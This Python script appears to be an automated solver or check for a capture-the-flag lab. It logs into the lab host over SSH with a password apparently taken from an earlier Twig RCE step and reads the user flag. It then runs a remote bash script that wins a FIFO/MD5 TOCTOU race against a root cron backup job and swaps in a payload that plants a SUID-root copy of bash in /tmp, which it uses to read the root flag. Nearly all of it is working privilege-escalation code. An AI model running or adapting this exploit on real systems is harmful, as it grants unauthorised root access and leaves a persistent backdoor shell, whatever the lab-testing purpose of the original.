#!/usr/bin/env python3
"""Independent SSH player path using an explicit FIFO-open handshake for TOCTOU."""
from __future__ import annotations

import os
from pathlib import Path

import paramiko

HOST = os.environ.get("RACE_SSH_HOST", "127.0.0.1")
PORT = int(os.environ.get("RACE_SSH_PORT", "18022"))
PASSWORD_FILE = Path(os.environ.get("RACE_MAX_PASSWORD_FILE", "/tmp/race-max-password"))
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"].strip()
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"].strip()


def main() -> None:
    password = PASSWORD_FILE.read_text(encoding="utf-8").strip()
    if not password:
        raise SystemExit("Twig RCE did not yield a non-empty max SSH password")

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username="max",
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=15,
        auth_timeout=15,
        banner_timeout=15,
    )
    try:
        _stdin, stdout, stderr = client.exec_command("cat /home/max/user.txt", timeout=20)
        user_flag = stdout.read().decode("utf-8", errors="replace").strip()
        user_error = stderr.read().decode("utf-8", errors="replace").strip()
        if stdout.channel.recv_exit_status() != 0 or user_flag != EXPECTED_USER:
            raise AssertionError(
                "real SSH max session did not return the exact User Flag: "
                + (user_error or repr(user_flag))
            )
        print("PASS: independent SSH login as max and exact User Flag retrieval")

        remote_script = r"""set -euo pipefail
target=/usr/local/share/race-scripts/offsite-backup.sh
fifo=/usr/local/share/race-scripts/race-ci-pipe
ready=/tmp/race-fifo-reader-ready
go=/tmp/race-fifo-reader-go
payload=/tmp/race-root-check
writer_pid=
cleanup() {
    if [ -n "$writer_pid" ]; then kill "$writer_pid" 2>/dev/null || true; fi
    rm -f "$target" "$fifo" "$ready" "$go" "$payload"
}
trap cleanup EXIT
rm -f "$target" "$fifo" "$ready" "$go" "$payload"
mkfifo "$target"
(
    exec 3>"$target"
    : > "$ready"
    while [ ! -e "$go" ]; do sleep 0.02; done
    cat /usr/local/share/race-scripts/backup/offsite-backup.sh >&3
    exec 3>&-
) &
writer_pid=$!
ready_seen=0
for attempt in $(seq 1 90); do
    if [ -f "$ready" ]; then ready_seen=1; break; fi
    sleep 1
done
if [ "$ready_seen" -ne 1 ]; then
    echo "root cron did not open the FIFO for reading within 90 seconds" >&2
    exit 1
fi
mv "$target" "$fifo"
cat > "$target" <<'PAYLOAD'
#!/bin/bash
cp /bin/bash /tmp/race-root-check
chmod 4755 /tmp/race-root-check
PAYLOAD
chmod 0755 "$target"
: > "$go"
wait "$writer_pid"
ready=0
for attempt in $(seq 1 20); do
    if [ -u "$payload" ]; then ready=1; break; fi
    sleep 1
done
if [ "$ready" -ne 1 ]; then
    echo "replacement script did not execute with root privileges" >&2
    exit 1
fi
"$payload" -p -c 'test "$(id -u)" = 0; printf "ROOT_UID="; id -u; cat /root/root.txt'
"""
        stdin, stdout, stderr = client.exec_command("timeout 110s bash -s", timeout=120)
        stdin.write(remote_script)
        stdin.flush()
        stdin.channel.shutdown_write()
        root_output = stdout.read().decode("utf-8", errors="replace")
        root_error = stderr.read().decode("utf-8", errors="replace")
        status = stdout.channel.recv_exit_status()
        if status != 0:
            raise AssertionError(
                "max SSH session failed to win the FIFO/MD5 TOCTOU race: "
                + (root_error or root_output[-2000:])
            )
        lines = [line.strip() for line in root_output.splitlines() if line.strip()]
        if "ROOT_UID=0" not in lines or EXPECTED_ROOT not in lines:
            raise AssertionError(
                "privileged SSH session did not return UID 0 and the exact Root Flag: "
                + repr(lines[-10:])
            )
        print("PASS: max SSH session synchronized on the root FIFO reader, won the MD5 TOCTOU race and retrieved the exact Root Flag")
    finally:
        client.close()


if __name__ == "__main__":
    main()
